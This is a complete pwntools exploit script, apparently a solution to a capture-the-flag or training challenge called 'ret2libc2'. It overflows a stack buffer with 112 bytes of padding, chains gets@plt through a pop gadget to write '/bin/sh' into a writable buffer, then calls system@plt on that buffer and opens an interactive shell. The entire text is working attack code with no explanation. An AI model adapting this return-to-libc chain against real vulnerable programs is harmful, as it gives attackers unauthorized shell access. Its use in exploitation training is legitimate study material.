
from pwn import *

context.arch = 'i386'

p = process('./ret2libc2')

gets_plt = 0x08048460
system_plt = 0x08048490
pop_ebx = 0x0804843d
buf2 = 0x0804a080

payload = b'A' * 112
payload += p32(gets_plt)
payload += p32(pop_ebx)
payload += p32(buf2)
payload += p32(system_plt)
payload += p32(0xdeadbeef)
payload += p32(buf2)

p.sendline(payload)
p.sendline(b'/bin/sh')
p.interactive()
